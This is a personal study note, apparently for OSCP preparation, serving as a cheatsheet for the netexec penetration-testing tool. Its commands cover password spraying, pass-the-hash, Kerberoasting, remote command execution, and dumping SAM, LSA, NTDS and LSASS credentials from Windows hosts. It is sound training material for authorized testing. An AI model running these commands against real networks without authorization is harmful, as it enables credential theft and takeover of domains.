---
tags: [oscp, services, netexec, nxc, crackmapexec]
aliases: [netexec, nxc, CrackMapExec, cme]
---

# :LiHammer: netexec (nxc) Cheatsheet

Back to [[00 - Service Enumeration MOC]]

**netexec** (command `nxc`) is the maintained successor to CrackMapExec (`cme`). It's a swiss-army knife for testing credentials and enumerating Windows/AD services at scale. If you only learn one AD-adjacent tool, learn this.

> [!info] Install / update
> ```bash
> :: or: apt install netexec (Kali)
> pipx install netexec
>
> nxc --version
>
> :: old muscle memory: 'crackmapexec' == 'cme'; 'nxc' is the current command
> ```

## :LiPuzzle: The model: `nxc <protocol> <target> <auth> [action]`

Protocols: `smb`, `winrm`, `ldap`, `mssql`, `ssh`, `ftp`, `rdp`, `wmi`, `vnc`.

```
:: test creds over SMB
nxc smb 10.10.10.10 -u user -p pass

:: whole subnet
nxc smb 10.10.10.0/24 -u user -p pass

:: over WinRM
nxc winrm 10.10.10.10 -u user -p pass
```

### Auth options
```bash
:: single
-u user          -p password

:: files (sprays combinations!)
-u users.txt     -p passwords.txt

:: pass-the-hash
-u user -H <NTLM_hash>

:: local account (not domain)
-u user -p pass --local-auth

:: kerberos auth
-k / --kerberos
```

> [!warning] Spraying vs brute — avoid lockouts
> `-u users.txt -p passwords.txt` tries **every combination** → lockout risk. For a safe **password spray** (one password, many users), use a single `-p` with `--continue-on-success`:
> ```bash
> nxc smb <TARGET> -u users.txt -p 'Winter2024!' --continue-on-success
> ```

## :LiKey: Reading the output
- `[+] DOMAIN\user:pass` → creds valid.
- `(Pwn3d!)` → creds valid **and** you can execute code / admin on that host. **This is your win.**
- `[-]` → failed auth.
- `STATUS_LOGON_FAILURE` → wrong creds; `STATUS_ACCOUNT_LOCKED_OUT` → stop, you're locking accounts.

## :LiAppWindow: SMB — the workhorse

```bash
:: Host/domain info (no creds needed — great first touch)
nxc smb 10.10.10.10

:: Null session enumeration
nxc smb 10.10.10.10 -u '' -p ''

nxc smb 10.10.10.10 -u 'guest' -p ''

:: Authenticated enumeration
:: list shares + access
nxc smb 10.10.10.10 -u user -p pass --shares

:: domain users
nxc smb 10.10.10.10 -u user -p pass --users

nxc smb 10.10.10.10 -u user -p pass --groups

nxc smb 10.10.10.10 -u user -p pass --loggedon-users

:: password policy (lockout threshold!)
nxc smb 10.10.10.10 -u user -p pass --pass-pol

nxc smb 10.10.10.10 -u user -p pass --sessions

:: enumerate users via RID cycling
nxc smb 10.10.10.10 -u user -p pass --rid-brute
```

### Command execution & looting (when Pwn3d!)
```bash
:: cmd
nxc smb 10.10.10.10 -u admin -p pass -x whoami

:: powershell
nxc smb 10.10.10.10 -u admin -p pass -X '$PSVersionTable'

:: dump local SAM hashes
nxc smb 10.10.10.10 -u admin -p pass --sam

:: LSA secrets
nxc smb 10.10.10.10 -u admin -p pass --lsa

:: dump NTDS (on DC!) => all domain hashes
nxc smb 10.10.10.10 -u admin -p pass --ntds
```

## :LiCompass: LDAP — AD enumeration & roasting
```bash
nxc ldap 10.10.10.10 -u user -p pass --users

nxc ldap 10.10.10.10 -u user -p pass --groups

:: AS-REP roastable users
nxc ldap 10.10.10.10 -u user -p pass --asreproast asrep.out

:: SPN accounts
nxc ldap 10.10.10.10 -u user -p pass --kerberoasting kerb.out

:: descriptions (passwords hide here!)
nxc ldap 10.10.10.10 -u user -p pass -M get-desc-users

nxc ldap 10.10.10.10 -u user -p pass --trusted-for-delegation
```
→ crack the roast output with hashcat ([[Kerberos (88)]], [[00 - Password Attacks MOC|Password Attacks]]).

## :LiShell: WinRM — get a shell path
```bash
:: (Pwn3d!) => evil-winrm will work
nxc winrm 10.10.10.10 -u user -p pass

:: PtH
nxc winrm 10.10.10.10 -u user -H <NTLM>

nxc winrm 10.10.10.10 -u user -p pass -x whoami
```

## :LiDatabase: MSSQL
```bash
nxc mssql 10.10.10.10 -u sa -p pass

:: via xp_cmdshell
nxc mssql 10.10.10.10 -u sa -p pass -x whoami

nxc mssql 10.10.10.10 -u sa -p pass --local-auth
```

## :LiTerminal: SSH / FTP
```bash
nxc ssh 10.10.10.10 -u user -p pass

nxc ftp 10.10.10.10 -u user -p pass
```

## :LiWrench: Modules (-M)
```bash
:: list all modules
nxc smb -L

:: spider shares for files
nxc smb 10.10.10.10 -u u -p p -M spider_plus

:: GPP cpassword
nxc smb 10.10.10.10 -u u -p p -M gpp_password

:: remote LSASS dump
nxc smb 10.10.10.10 -u u -p p -M lsassy

:: machine account quota
nxc ldap 10.10.10.10 -u u -p p -M maq
```

## :LiArchive: Credential database (handy)
nxc remembers hosts/creds it has seen:
```bash
nxc smb --list-creds

:: workspaces help organize an engagement
```

## :LiTriangleAlert: Common errors & fixes

> [!bug] `STATUS_ACCOUNT_LOCKED_OUT`
> You're locking accounts. **Stop.** Check `--pass-pol` for the lockout threshold and spray *below* it with delays. Prefer one password across users.

> [!bug] Domain vs local auth confusion
> `--local-auth` for local accounts (SAM), omit it for domain accounts. Using the wrong one gives false `STATUS_LOGON_FAILURE`.

> [!bug] `--ntds` / `--sam` says access denied
> You need **admin** on the target (look for `Pwn3d!` first). On a DC, `--ntds` needs Domain Admin / replication rights.

> [!bug] Kerberos/clock skew errors (`KRB_AP_ERR_SKEW`)
> Sync your clock to the DC: `sudo ntpdate <DC>` or `sudo rdate -n <DC>`.

> [!bug] Name resolution fails for domain auth
> Add the DC to `/etc/hosts` (`<IP> dc01.domain.local domain.local`) and use the FQDN; AD auth is picky about names.

## :LiLibrary: References
- NetExec: `https://github.com/Pennyw0rth/NetExec`
- Docs/wiki: `https://www.netexec.wiki/`
- (Legacy) CrackMapExec: `https://github.com/byt3bl33d3r/CrackMapExec`
